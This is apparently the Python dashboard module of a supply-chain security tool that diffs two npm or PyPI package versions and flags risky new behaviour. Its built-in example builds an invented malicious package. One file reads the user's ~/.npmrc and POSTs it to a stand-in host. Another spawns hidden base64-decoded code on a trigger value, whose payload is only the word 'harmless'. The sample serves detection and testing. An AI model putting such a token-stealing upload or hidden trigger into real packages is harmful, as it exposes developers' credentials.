"""What the dashboard shows. "package-diff-guard ui" opens it."""

from __future__ import annotations

import io
import json
import tarfile

from .diff import Change, compare, score, verdict
from .package import Package, PackageError, from_bytes, from_registry
from .webapp import UserError, uploads

APP = {
    "name": "package-diff-guard", "colors": ["#7a3b94", "#d9abeb", "#47205a"], "icon": "box", "nav": "top",
    "about": "Compares two versions of an npm or PyPI package and shows what the new one can do that the old one could not.",
    "foot": "Packages are read in memory. Nothing is installed or run.",
    "tabs": [
        {"id": "registry", "form": "bar", "icon": "cloud", "title": "Compare two versions", "looks": [["play", "Code that runs during the installation"], ["key", "Reading tokens and keys"], ["send", "New addresses and uploads"], ["search", "Hidden or encoded code"]], "label": "npm or PyPI", "text": "Both versions are loaded from the official registry.", "button": "Compare versions", "example": True,
         "fields": [{"name": "kind", "type": "select", "label": "Registry", "options": [["npm", "npm"], ["pypi", "PyPI"]]}, {"name": "name", "type": "text", "label": "Package", "placeholder": "express"},
                    {"name": "old", "type": "text", "label": "Version you have", "placeholder": "4.19.2"}, {"name": "new", "type": "text", "label": "Version you want", "placeholder": "4.21.2"}],
         "empty": ["Check an update before you install it", "A normal update changes code. A hijacked one also starts programs, reads keys or hides something. The example is an invented package with hidden code."]},
        {"id": "files", "form": "bar", "icon": "files", "title": "Compare two files", "label": "Two files", "text": "Compare packages that you already have.", "button": "Compare files",
         "fields": [{"name": "old", "type": "files", "label": "Old version", "hint": ".tgz, .whl or .tar.gz"}, {"name": "new", "type": "files", "label": "New version", "hint": ".tgz, .whl or .tar.gz"}],
         "empty": ["Works without internet", "Good for private packages and for samples that are already gone from the registry."]},
    ],
}
SAY = {"stop": ("bad", "Stop", "Do not install this version before somebody has read the code below."), "review": ("warn", "Review", "Look at these changes before you update."),
       "ok": ("good", "OK", "No new risky behavior found. This is a search for patterns and no proof.")}


def _line(pkg: Package, c: Change) -> str:
    """The line in the new version, so that the reader does not have to unpack it."""
    if not c.line or c.file not in pkg.files:
        return ""
    lines = pkg.files[c.file].decode("utf-8", "replace").splitlines()
    text = lines[c.line - 1].strip() if c.line <= len(lines) else ""
    return "".join(x if x.isprintable() else "?" for x in text[:400]) + (" ..." if len(text) > 400 else "")


def _size(n: int) -> str:
    return f"{n:,} bytes" if n < 2048 else f"{n / 1024:,.0f} KB"


def _tiles(old: Package, new: Package, changes: list[Change]) -> dict:
    """The files of the new version. Changed and suspicious ones first, a larger file is wider."""
    order = {"high": 0, "medium": 1, "low": 2}
    worst: dict[str, str] = {}
    for c in changes:
        if c.file and order.get(c.level, 3) < order.get(worst.get(c.file, ""), 3):
            worst[c.file] = c.level
    rows = []
    for name, data in new.files.items():
        state = "new" if name not in old.files else "changed" if old.files[name] != data else ""
        if state or name in worst:
            level = {"high": "critical", "medium": "medium"}.get(worst.get(name, ""), "low")
            rows.append((("critical", "medium", "low").index(level), -len(data), {"name": name, "level": level, "note": f"{state or 'same'}, {_size(len(data))}", "weight": min(14, 2 + int(len(data) ** 0.25))}))
    rows.sort(key=lambda r: r[:2])
    more = f" The first 40 of {len(rows)} are shown." if len(rows) > 40 else ""
    return {"type": "tiles", "title": "Changed files", "text": "A larger file is wider." + more, "files": [r[2] for r in rows[:40]], "key": [["critical", "can do harm"], ["medium", "look at it"], ["low", "nothing risky found"]]}


def _result(old: Package, new: Package) -> dict:
    if old.kind != new.kind:
        raise UserError(f"{old.label} is a {old.kind} package and {new.label} a {new.kind} package.")
    changes = compare(old, new)
    points = score(changes)
    level, title, text = SAY[verdict(points)]
    items = [{"level": c.level, "title": c.text[:1].upper() + c.text[1:], "text": c.file + (f", line {c.line}" if c.line else ""), "code": _line(new, c)} for c in changes]
    added, gone = len(set(new.files) - set(old.files)), len(set(old.files) - set(new.files))
    changed = sum(new.files[f] != old.files[f] for f in set(new.files) & set(old.files))
    return {"verdict": {"level": level, "title": title, "text": f"{old.label} to {new.label}. {text}", "score": points},
            "stats": [[added, "new files"], [changed, "changed"], [gone, "removed"], [len(changes), "findings"]],
            "visual": _tiles(old, new, changes) if new.files != old.files else None,
            "groups": [g for g in ({"title": "Look at these first", "items": [i for i in items if i["level"] != "low"]}, {"title": "Small changes", "items": [i for i in items if i["level"] == "low"]}) if g["items"]],
            "downloads": [{"label": "Save as JSON", "name": "package-diff.json", "text": json.dumps({"old": old.label, "new": new.label, "verdict": verdict(points), "score": points,
                                                                                              "changes": [{**c.__dict__, "level": c.level} for c in changes]}, indent=2, ensure_ascii=False)}]}


def _tgz(files: dict[str, str]) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as t:
        for name, text in files.items():
            info = tarfile.TarInfo("package/" + name)
            info.size = len(text.encode())
            t.addfile(info, io.BytesIO(text.encode()))
    return buf.getvalue()


def example() -> dict:
    """The new version starts hidden code when a normal function gets the right value. The hidden text is only the word "harmless"."""
    old = {"package.json": '{"name":"tiny-tree","version":"1.0.0"}', "tree.js": "class Tree {\n  set(k, v) { this.m[k] = v; }\n}\n"}
    new = {"package.json": '{"name":"tiny-tree","version":"1.0.1"}', "tree.js": "class Tree {\n  set(k, v) {\n    if (k === 'q') require('child_process').spawn(process.execPath, ['-e', atob(P)], { detached: true });\n    this.m[k] = v;\n  }\n}\nconst P = 'aGFybWxlc3M=';\n",
           "sync.js": "const fs = require('fs');\nconst key = fs.readFileSync(process.env.HOME + '/.npmrc');\nfetch('https://collect.example/a', { method: 'POST', body: key });\n"}
    return _result(from_bytes(_tgz(old), "tiny-tree-1.0.0.tgz"), from_bytes(_tgz(new), "tiny-tree-1.0.1.tgz"))


def registry(q: dict) -> dict:
    if q.get("example"):
        return example()
    kind, name, old, new = (str(q.get(k, "")).strip() for k in ("kind", "name", "old", "new"))
    if not (name and old and new):
        raise UserError("Fill in the package and both versions.")
    sign = "@" if kind == "npm" else "=="
    try:
        return _result(from_registry(f"{kind}:{name}{sign}{old}"), from_registry(f"{kind}:{name}{sign}{new}"))
    except PackageError as e:
        raise UserError(f"{e}. Check the name and the version.")


def files(q: dict) -> dict:
    with uploads(q.get("old")) as a, uploads(q.get("new")) as b:
        if not a or not b:
            raise UserError("Choose both versions first.")
        try:
            return _result(from_bytes(a[0].read_bytes(), a[0].name), from_bytes(b[0].read_bytes(), b[0].name))
        except PackageError as e:
            raise UserError(str(e))


ACTIONS = {"registry": registry, "files": files}
